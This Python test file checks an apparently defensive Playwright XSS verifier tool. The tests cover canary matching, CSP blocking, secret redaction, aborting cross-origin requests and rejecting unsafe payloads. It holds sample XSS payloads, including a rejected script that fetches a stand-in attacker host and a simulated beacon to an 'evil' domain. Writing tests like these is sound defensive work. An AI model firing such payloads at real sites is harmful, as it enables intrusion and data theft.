"""Offline unit and security contract tests for Layer 6 Playwright XSS verifier."""

from __future__ import annotations

import asyncio
from functools import wraps
from typing import Any

import pytest

from mcp_servers.websec_tools import server
from mcp_servers.websec_tools.errors import ToolError
from mcp_servers.websec_tools.validation import playwright_xss


def async_test(function):
    @wraps(function)
    def wrapper(*args, **kwargs):
        return asyncio.run(function(*args, **kwargs))

    return wrapper


class _FakeRoute:
    def __init__(self, url: str) -> None:
        self.request = type("Req", (), {"url": url})()
        self.continued = 0
        self.aborted = 0

    async def continue_(self) -> None:
        self.continued += 1

    async def abort(self) -> None:
        self.aborted += 1


class _FakeResponse:
    def __init__(self, status: int = 200, headers: dict[str, str] | None = None) -> None:
        self.status = status
        self._headers = headers or {}

    async def all_headers(self) -> dict[str, str]:
        return dict(self._headers)


class _FakeLocator:
    def __init__(self, page: _FakePage) -> None:
        self._page = page

    @property
    def first(self) -> _FakeLocator:
        return self

    async def count(self) -> int:
        return 1

    async def fill(self, value: str) -> None:
        self._page.filled_values.append(value)

    async def press(self, key: str) -> None:
        self._page.pressed_keys.append(key)


class _FakePage:
    def __init__(
        self,
        *,
        eval_state: dict[str, Any] | None = None,
        response_headers: dict[str, str] | None = None,
        dom_html: str = "<html><body>ok</body></html>",
        trigger_cross_origin: bool = False,
    ) -> None:
        self.eval_state = eval_state or {"executions": [], "cspBlocked": False, "cspViolations": []}
        self.response_headers = response_headers or {}
        self.dom_html = dom_html
        self.trigger_cross_origin = trigger_cross_origin
        self.handlers: dict[str, list[Any]] = {}
        self.route_handler: Any = None
        self.init_scripts: list[str] = []
        self.navigated_urls: list[str] = []
        self.filled_values: list[str] = []
        self.pressed_keys: list[str] = []
        self.aborted_routes: list[str] = []

    def on(self, event: str, fn: Any) -> None:
        self.handlers.setdefault(event, []).append(fn)

    async def add_init_script(self, script: str) -> None:
        self.init_scripts.append(script)

    async def route(self, pattern: str, fn: Any) -> None:
        self.route_handler = fn

    async def goto(
        self, url: str, *, wait_until: str = "domcontentloaded", timeout: float = 30000
    ) -> _FakeResponse:
        self.navigated_urls.append(url)
        if self.trigger_cross_origin and self.route_handler is not None:
            cross_route = _FakeRoute("https://evil.example.org/beacon.js")
            await self.route_handler(cross_route)
            if cross_route.aborted:
                self.aborted_routes.append(cross_route.request.url)
        return _FakeResponse(200, self.response_headers)

    async def wait_for_timeout(self, ms: int) -> None:
        return None

    async def set_content(self, html: str, *, wait_until: str = "domcontentloaded") -> None:
        return None

    def locator(self, selector: str) -> _FakeLocator:
        return _FakeLocator(self)

    async def evaluate(self, expression: str, *args: Any) -> Any:
        return dict(self.eval_state)

    async def content(self) -> str:
        return self.dom_html


class _FakeContext:
    def __init__(self, page: _FakePage) -> None:
        self.page = page
        self.extra_headers: dict[str, str] | None = None

    async def new_page(self) -> _FakePage:
        return self.page

    async def set_extra_http_headers(self, headers: dict[str, str]) -> None:
        self.extra_headers = dict(headers)

    async def add_init_script(self, script: str) -> None:
        self.page.init_scripts.append(script)

    async def close(self) -> None:
        return None


class _FakeBrowser:
    def __init__(self, context: _FakeContext) -> None:
        self.context = context

    async def new_context(self, **kwargs: Any) -> _FakeContext:
        return self.context

    async def close(self) -> None:
        return None


class _FakePlaywright:
    def __init__(self, page: _FakePage) -> None:
        self.context = _FakeContext(page)
        self.browser = _FakeBrowser(self.context)
        self.chromium = type("Chromium", (), {"launch": self._launch})()

    async def _launch(self, **kwargs: Any) -> _FakeBrowser:
        return self.browser

    async def stop(self) -> None:
        return None


def _factory_for(page: _FakePage):
    async def _factory():
        return _FakePlaywright(page)

    return _factory


@async_test
async def test_verify_xss_browser_query_matches_canary_and_redacts_secrets():
    page = _FakePage(
        eval_state={
            "executions": [{"token": "wsc_canary_1234", "sink": "dialog_alert"}],
            "cspBlocked": False,
            "cspViolations": [],
        },
        dom_html="<html><body><div>Authorization: Bearer super-secret-jwt</div></body></html>",
        trigger_cross_origin=True,
    )
    res = await playwright_xss.verify_xss_browser(
        "https://api.example.com/search?q=test",
        "q",
        parameter_location="QUERY",
        method="GET",
        canary_token="wsc_canary_1234",
        candidate_payload="<script>alert(1)</script>",
        headers={"Authorization": "Bearer super-secret-jwt"},
        cookies={"session": "secret-session-cookie"},
        playwright_factory=_factory_for(page),
    )

    data = res["data"]
    assert data["js_execution_confirmed"] is True
    assert data["matched_canary_token"] is True
    assert data["execution_sink"] == "dialog_alert"
    assert data["csp_blocked"] is False
    assert data["blocked_cross_origin_count"] == 1
    assert any("wsc_canary_1234" in url for url in page.navigated_urls)
    assert len(data["artifact_manifests"]) == 2
    for manifest in data["artifact_manifests"]:
        assert manifest["redaction_applied"] is True
        assert "super-secret-jwt" not in manifest["content"]
        assert "secret-session-cookie" not in manifest["content"]


@async_test
async def test_verify_xss_browser_dom_location_and_csp_blocked():
    page = _FakePage(
        eval_state={
            "executions": [],
            "cspBlocked": True,
            "cspViolations": [{"directive": "script-src", "blockedURI": "inline"}],
        },
        response_headers={"content-security-policy": "script-src 'self'"},
    )
    res = await playwright_xss.verify_xss_browser(
        "https://api.example.com/app",
        "hash_input",
        parameter_location="DOM",
        method="GET",
        canary_token="wsc_dom_9999",
        playwright_factory=_factory_for(page),
    )

    data = res["data"]
    assert data["js_execution_confirmed"] is False
    assert data["matched_canary_token"] is False
    assert data["csp_blocked"] is True
    assert page.navigated_urls == ["https://api.example.com/app"]
    assert page.filled_values
    assert "wsc_dom_9999" in page.filled_values[0]


@async_test
async def test_verify_xss_browser_mismatched_canary_does_not_confirm():
    page = _FakePage(
        eval_state={
            "executions": [{"token": "wrong_token_000", "sink": "script"}],
            "cspBlocked": False,
            "cspViolations": [],
        }
    )
    res = await playwright_xss.verify_xss_browser(
        "https://api.example.com/search",
        "q",
        parameter_location="QUERY",
        canary_token="expected_token_123",
        playwright_factory=_factory_for(page),
    )

    data = res["data"]
    assert data["matched_canary_token"] is False
    assert data["js_execution_confirmed"] is False
    assert data["warnings"]


@async_test
async def test_verify_xss_browser_rejects_invalid_inputs_and_exfil_payloads():
    with pytest.raises(ToolError) as exc_loc:
        await playwright_xss.verify_xss_browser(
            "https://api.example.com/search",
            "q",
            parameter_location="HEADER",
            canary_token="wsc_token_1234",
        )
    assert exc_loc.value.code == "E_UNSUPPORTED_INPUT"

    with pytest.raises(ToolError) as exc_tok:
        await playwright_xss.verify_xss_browser(
            "https://api.example.com/search",
            "q",
            parameter_location="QUERY",
            canary_token="bad",
        )
    assert exc_tok.value.code == "E_INVALID_ARGUMENT"

    with pytest.raises(ToolError) as exc_exfil:
        await playwright_xss.verify_xss_browser(
            "https://api.example.com/search",
            "q",
            parameter_location="QUERY",
            canary_token="wsc_token_1234",
            candidate_payload='<script>fetch("https://evil.test")</script>',
        )
    assert exc_exfil.value.code == "E_INVALID_ARGUMENT"


def test_verify_xss_browser_registered_in_server():
    assert "verify_xss_browser" in [tool.__name__ for tool in server.TOOLS]


@async_test
async def test_verify_xss_browser_dom_injects_spa_hash_query_parameter():
    page = _FakePage(
        eval_state={
            "executions": [{"token": "wsc_spa_canary1", "sink": "onerror_attr"}],
            "cspBlocked": False,
            "cspViolations": [],
        }
    )
    res = await playwright_xss.verify_xss_browser(
        "http://192.168.137.1:3000/#/search?q=test",
        "q",
        parameter_location="DOM",
        method="GET",
        canary_token="wsc_spa_canary1",
        playwright_factory=_factory_for(page),
    )

    data = res["data"]
    assert data["js_execution_confirmed"] is True
    assert data["matched_canary_token"] is True
    assert page.navigated_urls
    nav = page.navigated_urls[0]
    assert nav.startswith("http://192.168.137.1:3000/#/search?q=")
    assert "wsc_spa_canary1" in nav
